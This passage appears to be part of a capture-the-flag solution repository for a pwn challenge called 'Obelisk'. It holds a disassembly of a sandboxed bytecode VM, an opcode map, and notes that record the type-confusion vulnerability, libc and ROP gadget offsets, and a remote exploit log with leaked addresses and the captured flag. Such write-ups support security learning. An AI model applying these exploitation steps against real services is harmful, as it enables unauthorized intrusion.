    176e:	ba 08 00 00 00       	mov    edx,0x8
    1773:	bf 01 00 00 00       	mov    edi,0x1
    1778:	e8 f3 f8 ff ff       	call   1070 <write@plt>
    177d:	44 89 e2             	mov    edx,r12d
    1780:	44 8d 62 04          	lea    r12d,[rdx+0x4]
    1784:	44 3b 64 24 04       	cmp    r12d,DWORD PTR [rsp+0x4]
    1789:	77 59                	ja     17e4 <__cxa_finalize@plt+0x6c4>
    178b:	8d 42 01             	lea    eax,[rdx+0x1]
    178e:	0f b6 5c 05 00       	movzx  ebx,BYTE PTR [rbp+rax*1+0x0]
    1793:	8d 42 02             	lea    eax,[rdx+0x2]
    1796:	0f b6 4c 05 00       	movzx  ecx,BYTE PTR [rbp+rax*1+0x0]
    179b:	8d 42 03             	lea    eax,[rdx+0x3]
    179e:	0f b6 74 05 00       	movzx  esi,BYTE PTR [rbp+rax*1+0x0]
    17a3:	89 d0                	mov    eax,edx
    17a5:	0f b6 44 05 00       	movzx  eax,BYTE PTR [rbp+rax*1+0x0]
    17aa:	83 f0 5a             	xor    eax,0x5a
    17ad:	3c 0b                	cmp    al,0xb
    17af:	77 27                	ja     17d8 <__cxa_finalize@plt+0x6b8>
    17b1:	0f b6 c0             	movzx  eax,al
    17b4:	49 63 04 86          	movsxd rax,DWORD PTR [r14+rax*4]
    17b8:	4c 01 f0             	add    rax,r14
    17bb:	ff e0                	jmp    rax
    17bd:	83 e3 07             	and    ebx,0x7
    17c0:	49 8d 34 df          	lea    rsi,[r15+rbx*8]
    17c4:	ba 08 00 00 00       	mov    edx,0x8
    17c9:	bf 00 00 00 00       	mov    edi,0x0
    17ce:	e8 46 fa ff ff       	call   1219 <__cxa_finalize@plt+0xf9>
    17d3:	44 89 e2             	mov    edx,r12d
    17d6:	eb a8                	jmp    1780 <__cxa_finalize@plt+0x660>
    17d8:	48 8d 3d 57 08 00 00 	lea    rdi,[rip+0x857]        # 2036 <__cxa_finalize@plt+0xf16>
    17df:	e8 ac fa ff ff       	call   1290 <__cxa_finalize@plt+0x170>
    17e4:	48 8b 44 24 18       	mov    rax,QWORD PTR [rsp+0x18]
    17e9:	64 48 2b 04 25 28 00 	sub    rax,QWORD PTR fs:0x28
    17f0:	00 00 
    17f2:	75 0f                	jne    1803 <__cxa_finalize@plt+0x6e3>
    17f4:	48 83 c4 28          	add    rsp,0x28
    17f8:	5b                   	pop    rbx
    17f9:	5d                   	pop    rbp
    17fa:	41 5c                	pop    r12
    17fc:	41 5d                	pop    r13
    17fe:	41 5e                	pop    r14
    1800:	41 5f                	pop    r15
    1802:	c3                   	ret
    1803:	e8 98 f8 ff ff       	call   10a0 <__stack_chk_fail@plt>
    1808:	55                   	push   rbp
    1809:	53                   	push   rbx
    180a:	48 83 ec 18          	sub    rsp,0x18
    180e:	64 48 8b 04 25 28 00 	mov    rax,QWORD PTR fs:0x28
    1815:	00 00 
    1817:	48 89 44 24 08       	mov    QWORD PTR [rsp+0x8],rax
    181c:	31 c0                	xor    eax,eax
    181e:	b9 00 00 00 00       	mov    ecx,0x0
    1823:	ba 02 00 00 00       	mov    edx,0x2
    1828:	be 00 00 00 00       	mov    esi,0x0
    182d:	48 8b 3d fc 27 00 00 	mov    rdi,QWORD PTR [rip+0x27fc]        # 4030 <stdin@GLIBC_2.2.5>
    1834:	e8 c7 f8 ff ff       	call   1100 <setvbuf@plt>
    1839:	b9 00 00 00 00       	mov    ecx,0x0
    183e:	ba 02 00 00 00       	mov    edx,0x2
    1843:	be 00 00 00 00       	mov    esi,0x0
    1848:	48 8b 3d d1 27 00 00 	mov    rdi,QWORD PTR [rip+0x27d1]        # 4020 <stdout@GLIBC_2.2.5>
    184f:	e8 ac f8 ff ff       	call   1100 <setvbuf@plt>
    1854:	b9 00 00 00 00       	mov    ecx,0x0
    1859:	ba 02 00 00 00       	mov    edx,0x2
    185e:	be 00 00 00 00       	mov    esi,0x0
    1863:	48 8b 3d d6 27 00 00 	mov    rdi,QWORD PTR [rip+0x27d6]        # 4040 <stderr@GLIBC_2.2.5>
    186a:	e8 91 f8 ff ff       	call   1100 <setvbuf@plt>
    186f:	be 00 00 00 00       	mov    esi,0x0
    1874:	48 8d 3d bf 07 00 00 	lea    rdi,[rip+0x7bf]        # 203a <__cxa_finalize@plt+0xf1a>
    187b:	b8 00 00 00 00       	mov    eax,0x0
    1880:	e8 8b f8 ff ff       	call   1110 <open@plt>
    1885:	85 c0                	test   eax,eax
    1887:	0f 88 22 02 00 00    	js     1aaf <__cxa_finalize@plt+0x98f>
    188d:	89 c3                	mov    ebx,eax
    188f:	ba 08 00 00 00       	mov    edx,0x8
    1894:	48 8d 35 c5 27 00 00 	lea    rsi,[rip+0x27c5]        # 4060 <stderr@GLIBC_2.2.5+0x20>
    189b:	89 c7                	mov    edi,eax
    189d:	e8 77 f9 ff ff       	call   1219 <__cxa_finalize@plt+0xf9>
    18a2:	89 df                	mov    edi,ebx
    18a4:	e8 27 f8 ff ff       	call   10d0 <close@plt>
    18a9:	bf 3c 00 00 00       	mov    edi,0x3c
    18ae:	e8 0d f8 ff ff       	call   10c0 <alarm@plt>
    18b3:	bf 00 00 00 00       	mov    edi,0x0
    18b8:	e8 83 f7 ff ff       	call   1040 <seccomp_init@plt>
    18bd:	48 89 c5             	mov    rbp,rax
    18c0:	48 85 c0             	test   rax,rax
    18c3:	0f 84 f0 01 00 00    	je     1ab9 <__cxa_finalize@plt+0x999>
    18c9:	b9 00 00 00 00       	mov    ecx,0x0
    18ce:	ba 00 00 00 00       	mov    edx,0x0
    18d3:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    18d8:	48 89 c7             	mov    rdi,rax
    18db:	b8 00 00 00 00       	mov    eax,0x0
    18e0:	e8 7b f7 ff ff       	call   1060 <seccomp_rule_add@plt>
    18e5:	89 c3                	mov    ebx,eax
    18e7:	b9 00 00 00 00       	mov    ecx,0x0
    18ec:	ba 01 00 00 00       	mov    edx,0x1
    18f1:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    18f6:	48 89 ef             	mov    rdi,rbp
    18f9:	b8 00 00 00 00       	mov    eax,0x0
    18fe:	e8 5d f7 ff ff       	call   1060 <seccomp_rule_add@plt>
    1903:	09 c3                	or     ebx,eax
    1905:	b9 00 00 00 00       	mov    ecx,0x0
    190a:	ba 02 00 00 00       	mov    edx,0x2
    190f:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1914:	48 89 ef             	mov    rdi,rbp
    1917:	b8 00 00 00 00       	mov    eax,0x0
    191c:	e8 3f f7 ff ff       	call   1060 <seccomp_rule_add@plt>
    1921:	09 c3                	or     ebx,eax
    1923:	b9 00 00 00 00       	mov    ecx,0x0
    1928:	ba 01 01 00 00       	mov    edx,0x101
    192d:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1932:	48 89 ef             	mov    rdi,rbp
    1935:	b8 00 00 00 00       	mov    eax,0x0
    193a:	e8 21 f7 ff ff       	call   1060 <seccomp_rule_add@plt>
    193f:	09 c3                	or     ebx,eax
    1941:	b9 00 00 00 00       	mov    ecx,0x0
    1946:	ba 03 00 00 00       	mov    edx,0x3
    194b:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1950:	48 89 ef             	mov    rdi,rbp
    1953:	b8 00 00 00 00       	mov    eax,0x0
    1958:	e8 03 f7 ff ff       	call   1060 <seccomp_rule_add@plt>
    195d:	09 c3                	or     ebx,eax
    195f:	b9 00 00 00 00       	mov    ecx,0x0
    1964:	ba 08 00 00 00       	mov    edx,0x8
    1969:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    196e:	48 89 ef             	mov    rdi,rbp
    1971:	b8 00 00 00 00       	mov    eax,0x0
    1976:	e8 e5 f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    197b:	09 c3                	or     ebx,eax
    197d:	b9 00 00 00 00       	mov    ecx,0x0
    1982:	ba 05 00 00 00       	mov    edx,0x5
    1987:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    198c:	48 89 ef             	mov    rdi,rbp
    198f:	b8 00 00 00 00       	mov    eax,0x0
    1994:	e8 c7 f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    1999:	09 c3                	or     ebx,eax
    199b:	b9 00 00 00 00       	mov    ecx,0x0
    19a0:	ba 06 01 00 00       	mov    edx,0x106
    19a5:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    19aa:	48 89 ef             	mov    rdi,rbp
    19ad:	b8 00 00 00 00       	mov    eax,0x0
    19b2:	e8 a9 f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    19b7:	09 c3                	or     ebx,eax
    19b9:	b9 00 00 00 00       	mov    ecx,0x0
    19be:	ba 09 00 00 00       	mov    edx,0x9
    19c3:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    19c8:	48 89 ef             	mov    rdi,rbp
    19cb:	b8 00 00 00 00       	mov    eax,0x0
    19d0:	e8 8b f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    19d5:	09 c3                	or     ebx,eax
    19d7:	b9 00 00 00 00       	mov    ecx,0x0
    19dc:	ba 0b 00 00 00       	mov    edx,0xb
    19e1:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    19e6:	48 89 ef             	mov    rdi,rbp
    19e9:	b8 00 00 00 00       	mov    eax,0x0
    19ee:	e8 6d f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    19f3:	09 c3                	or     ebx,eax
    19f5:	b9 00 00 00 00       	mov    ecx,0x0
    19fa:	ba 0c 00 00 00       	mov    edx,0xc
    19ff:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1a04:	48 89 ef             	mov    rdi,rbp
    1a07:	b8 00 00 00 00       	mov    eax,0x0
    1a0c:	e8 4f f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    1a11:	09 c3                	or     ebx,eax
    1a13:	b9 00 00 00 00       	mov    ecx,0x0
    1a18:	ba 3c 00 00 00       	mov    edx,0x3c
    1a1d:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1a22:	48 89 ef             	mov    rdi,rbp
    1a25:	b8 00 00 00 00       	mov    eax,0x0
    1a2a:	e8 31 f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    1a2f:	09 c3                	or     ebx,eax
    1a31:	b9 00 00 00 00       	mov    ecx,0x0
    1a36:	ba e7 00 00 00       	mov    edx,0xe7
    1a3b:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1a40:	48 89 ef             	mov    rdi,rbp
    1a43:	b8 00 00 00 00       	mov    eax,0x0
    1a48:	e8 13 f6 ff ff       	call   1060 <seccomp_rule_add@plt>
    1a4d:	09 c3                	or     ebx,eax
    1a4f:	b9 00 00 00 00       	mov    ecx,0x0
    1a54:	ba 0f 00 00 00       	mov    edx,0xf
    1a59:	be 00 00 ff 7f       	mov    esi,0x7fff0000
    1a5e:	48 89 ef             	mov    rdi,rbp
    1a61:	b8 00 00 00 00       	mov    eax,0x0
    1a66:	e8 f5 f5 ff ff       	call   1060 <seccomp_rule_add@plt>
    1a6b:	09 c3                	or     ebx,eax
    1a6d:	75 54                	jne    1ac3 <__cxa_finalize@plt+0x9a3>
    1a6f:	48 89 ef             	mov    rdi,rbp
    1a72:	e8 09 f6 ff ff       	call   1080 <seccomp_load@plt>
    1a77:	85 c0                	test   eax,eax
    1a79:	75 52                	jne    1acd <__cxa_finalize@plt+0x9ad>
    1a7b:	48 89 ef             	mov    rdi,rbp
    1a7e:	e8 2d f6 ff ff       	call   10b0 <seccomp_release@plt>
    1a83:	48 8d 74 24 04       	lea    rsi,[rsp+0x4]
    1a88:	ba 04 00 00 00       	mov    edx,0x4
    1a8d:	bf 00 00 00 00       	mov    edi,0x0
    1a92:	e8 82 f7 ff ff       	call   1219 <__cxa_finalize@plt+0xf9>
    1a97:	8b 5c 24 04          	mov    ebx,DWORD PTR [rsp+0x4]
    1a9b:	8d 43 ff             	lea    eax,[rbx-0x1]
    1a9e:	3d ff 3f 00 00       	cmp    eax,0x3fff
    1aa3:	76 32                	jbe    1ad7 <__cxa_finalize@plt+0x9b7>
    1aa5:	bf 00 00 00 00       	mov    edi,0x0
    1aaa:	e8 a1 f5 ff ff       	call   1050 <_exit@plt>
    1aaf:	bf 01 00 00 00       	mov    edi,0x1
    1ab4:	e8 97 f5 ff ff       	call   1050 <_exit@plt>
    1ab9:	bf 01 00 00 00       	mov    edi,0x1
    1abe:	e8 8d f5 ff ff       	call   1050 <_exit@plt>
    1ac3:	bf 01 00 00 00       	mov    edi,0x1
    1ac8:	e8 83 f5 ff ff       	call   1050 <_exit@plt>
    1acd:	bf 01 00 00 00       	mov    edi,0x1
    1ad2:	e8 79 f5 ff ff       	call   1050 <_exit@plt>
    1ad7:	bf 00 40 00 00       	mov    edi,0x4000
    1adc:	e8 0f f6 ff ff       	call   10f0 <malloc@plt>
    1ae1:	48 89 c5             	mov    rbp,rax
    1ae4:	48 85 c0             	test   rax,rax
    1ae7:	74 63                	je     1b4c <__cxa_finalize@plt+0xa2c>
    1ae9:	89 da                	mov    edx,ebx
    1aeb:	48 89 c6             	mov    rsi,rax
    1aee:	bf 00 00 00 00       	mov    edi,0x0
    1af3:	e8 21 f7 ff ff       	call   1219 <__cxa_finalize@plt+0xf9>
    1af8:	ba 10 00 00 00       	mov    edx,0x10
    1afd:	48 8d 35 43 05 00 00 	lea    rsi,[rip+0x543]        # 2047 <__cxa_finalize@plt+0xf27>
    1b04:	bf 01 00 00 00       	mov    edi,0x1
    1b09:	e8 62 f5 ff ff       	call   1070 <write@plt>
    1b0e:	8b 74 24 04          	mov    esi,DWORD PTR [rsp+0x4]
    1b12:	48 89 ef             	mov    rdi,rbp
    1b15:	e8 ad f7 ff ff       	call   12c7 <__cxa_finalize@plt+0x1a7>
    1b1a:	ba 06 00 00 00       	mov    edx,0x6
    1b1f:	48 8d 35 32 05 00 00 	lea    rsi,[rip+0x532]        # 2058 <__cxa_finalize@plt+0xf38>
    1b26:	bf 01 00 00 00       	mov    edi,0x1
    1b2b:	e8 40 f5 ff ff       	call   1070 <write@plt>
    1b30:	48 8b 44 24 08       	mov    rax,QWORD PTR [rsp+0x8]
    1b35:	64 48 2b 04 25 28 00 	sub    rax,QWORD PTR fs:0x28
    1b3c:	00 00 
    1b3e:	75 16                	jne    1b56 <__cxa_finalize@plt+0xa36>
    1b40:	b8 00 00 00 00       	mov    eax,0x0
    1b45:	48 83 c4 18          	add    rsp,0x18
    1b49:	5b                   	pop    rbx
    1b4a:	5d                   	pop    rbp
    1b4b:	c3                   	ret
    1b4c:	bf 01 00 00 00       	mov    edi,0x1
    1b51:	e8 fa f4 ff ff       	call   1050 <_exit@plt>
    1b56:	e8 45 f5 ff ff       	call   10a0 <__stack_chk_fail@plt>

Disassembly of section .fini:

0000000000001b5c <.fini>:
    1b5c:	f3 0f 1e fa          	endbr64
    1b60:	48 83 ec 08          	sub    rsp,0x8
    1b64:	48 83 c4 08          	add    rsp,0x8
    1b68:	c3                   	ret
````

### `data/vm_opcodes.json`

````json
{
  "encoding": {
    "base_size": 4,
    "opcode_byte": "opcode XOR 0x5a",
    "register_index": "argument byte & 7",
    "load_imm_size": 12
  },
  "state": {
    "pie_data_self_pointer": "0x4008",
    "cookie": "0x4060 (8 bytes from /dev/urandom)",
    "registers": "0x4080 (8 qwords)",
    "object_count": "0x40c0",
    "objects": "0x40e0 (12 objects, 0x60 bytes each)",
    "object_fields": {
      "type": "+0x00",
      "length": "+0x08",
      "heap_pointer": "+0x10 (type 2 only)",
      "heap_pointer_xor_cookie": "+0x18 (type 2 only)",
      "inline_data": "+0x20..0x5f (64 bytes, type 1 only)"
    },
    "object0_data": "PIE + 0x4100"
  },
  "opcodes": [
    {"op": 0, "byte": "0x5a", "name": "HALT", "args": [], "effect": "return from VM interpreter"},
    {"op": 1, "byte": "0x5b", "name": "NEW_INLINE", "args": ["obj_idx", "len_reg", "unused"], "effect": "create type 1 object; len = REG[len_reg] with no upper bound; zero inline data"},
    {"op": 2, "byte": "0x58", "name": "NEW_HEAP", "args": ["obj_idx", "size_reg", "unused"], "effect": "create type 2 object; malloc(REG[size_reg]) if 1..0x2000 else malloc(0x80); store ptr and ptr^cookie"},
    {"op": 3, "byte": "0x59", "name": "WRITE_INLINE", "args": ["obj_idx", "off_reg", "val_reg"], "effect": "write REG[val_reg] to obj.inline + REG[off_reg]; only checks off+8 <= obj.len"},
    {"op": 4, "byte": "0x5e", "name": "READ_INLINE", "args": ["dest_reg", "obj_idx", "off_reg"], "effect": "read qword from obj.inline + REG[off_reg] into REG[dest_reg]; only checks off+8 <= obj.len"},
    {"op": 5, "byte": "0x5f", "name": "WRITE_HEAP", "args": ["obj_idx", "off_reg", "val_reg"], "effect": "type 2 write after ptr^cookie integrity check and bounds check"},
    {"op": 6, "byte": "0x5c", "name": "READ_HEAP", "args": ["dest_reg", "obj_idx", "off_reg"], "effect": "type 2 read after ptr^cookie integrity check and bounds check"},
    {"op": 7, "byte": "0x5d", "name": "META", "args": ["dest_reg", "obj_idx", "field_idx"], "effect": "read object field 0..3 (type, len, ptr, ptr^cookie) into REG[dest_reg]"},
    {"op": 8, "byte": "0x52", "name": "FREE", "args": ["obj_idx", "unused", "unused"], "effect": "free type 2 heap buffer and set object type to 0"},
    {"op": 9, "byte": "0x53", "name": "LOADI", "args": ["dest_reg", "0", "0", "imm64"], "effect": "load 64-bit little-endian immediate following the 4-byte base instruction"},
    {"op": 10, "byte": "0x50", "name": "WRITE_REG", "args": ["src_reg", "unused", "unused"], "effect": "write(1, &REG[src_reg], 8)"},
    {"op": 11, "byte": "0x51", "name": "READ_REG", "args": ["dest_reg", "unused", "unused"], "effect": "read 8 bytes from stdin into REG[dest_reg]"}
  ]
}
````

### `notes/flag_verification.txt`

````text
challenge=Obelisk
target=20.207.193.56:9104
attachment_sha256=843ba72eeb1101485d5a5c0e4d79592b567556f1e8c33c934cf23bd4c3b677a3
obelisk_sha256=0937719d04e6e75f44ad81ca84ec0eebe929013562b8040ac371302630f3f80f
libc_version=Ubuntu GLIBC 2.35-0ubuntu3.19
libc_sha256=fd9f181227edf8dbfa188b23bb67266f54af7682955073d019144609f41a6536
loader_sha256=51ef4809d4bef7f5f3a521c2c5af682cd777554a52c3ddd7b1be3f492eca0ad1
vulnerability=opcode 1 accepts unbounded type-1 inline length; opcodes 3/4 trust it, giving arbitrary qword read/write relative to PIE+0x4100
pie_leak_address=pie+0x4008
read_got_address=pie+0x3fb8
libc_read_offset=0x114760
libc_environ_offset=0x222200
saved_return_value=pie+0x1b1a
saved_return_slot_offset_from_environ=0x150
rop_gadgets=pop rdi 0x2a3e5; pop rsi 0x2be51; pop rdx;pop rbx;ret 0x90399; ret 0x29cd6; xchg edi,eax;ret 0x164e3e
local_selftest_1=local subprocess under real BPF seccomp stub matching 14-syscall allowlist -> LOCALFLAG{obelisk_test_ok}
local_selftest_2=localhost TCP wrapper normal -> LOCALFLAG{obelisk_test_ok}
local_selftest_3=localhost TCP wrapper with fd 3 occupied by blocking pipe -> LOCALFLAG{obelisk_test_ok}
remote_attempt_1=no output; hardcoded fd 3 read was replaced by xchg edi,eax dynamic fd transfer
remote_attempt_2=pie=0x60dcbf433000 libc=0x793fa3a0b000 environ=0x7ffebbf9ba78 slot=0x7ffebbf9b928 output_len=256
flag=BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}
````

### `notes/remote_run.json`

````json
{
  "challenge": "Obelisk",
  "target": "20.207.193.56:9104",
  "payload": {
    "length_prefix": 14996,
    "length_prefix_hex": "943a0000",
    "program_size": 14996,
    "read_slots": 1200,
    "write_slots": 40,
    "path": "/flag.txt"
  },
  "attempts": [
    {
      "attempt": 1,
      "status": "no_output",
      "pie": "0x57fd78dac000",
      "libc": "0x71de1fc2a000",
      "environ": "0x7fffa99aa0b8",
      "return_slot": "0x7fffa99a9f68",
      "return_slot_index": 1157,
      "chain_len": 27,
      "output_len": 0,
      "note": "Hardcoded read(3, ...) after open; likely failed/blocked because remote fd 3 was not the flag fd."
    },
    {
      "attempt": 2,
      "status": "success",
      "pie": "0x60dcbf433000",
      "pie_leak": "0x60dcbf437008",
      "libc": "0x793fa3a0b000",
      "read_got": "0x793fa3b1f760",
      "environ_symbol": "0x793fa3c2d200",
      "environ": "0x7ffebbf9ba78",
      "scan_start": "0x7ffebbf99500",
      "return_slot": "0x7ffebbf9b928",
      "return_slot_index": 1157,
      "return_slot_offset_from_environ": "0x150",
      "slot_mod16": 8,
      "chain_len": 28,
      "output_len": 256,
      "flag": "BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}"
    }
  ]
}
````
